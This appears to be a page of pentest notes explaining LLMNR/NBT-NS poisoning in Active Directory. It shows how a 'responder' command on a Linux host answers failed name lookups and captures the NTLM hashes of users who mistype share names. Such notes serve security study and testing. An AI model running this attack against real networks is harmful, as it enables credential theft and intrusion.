---
description: >-
  Active Directory security notes for LLMNR / NBT-NS Poisoning, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: right-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# LLMNR / NBT-NS Poisoning

If access is with a valid name, resolution first goes through the domain controller's DNS.

{% code overflow="wrap" %}
```bash
dir \\WS01\c$
```
{% endcode %}

If the name does not exist, Windows then attempts a resolution via `LLMNR` or `NBT-NS` in broadcast.

{% code overflow="wrap" %}
```bash
dir \\test\c$
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3326).png" alt=""><figcaption></figcaption></figure>

From Linux we can listen to these requests and respond with `Responder`.

{% code overflow="wrap" %}
```bash
sudo responder -I ens33
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3327).png" alt=""><figcaption></figcaption></figure>

If a victim enters the wrong share name, the query then falls on our machine.

{% code overflow="wrap" %}
```bash
dir \\test\c$
```
{% endcode %}

We then retrieve the NTLM hash of the account attempting the connection.

<figure><img src="../../.gitbook/assets/image (3328).png" alt=""><figcaption></figcaption></figure>
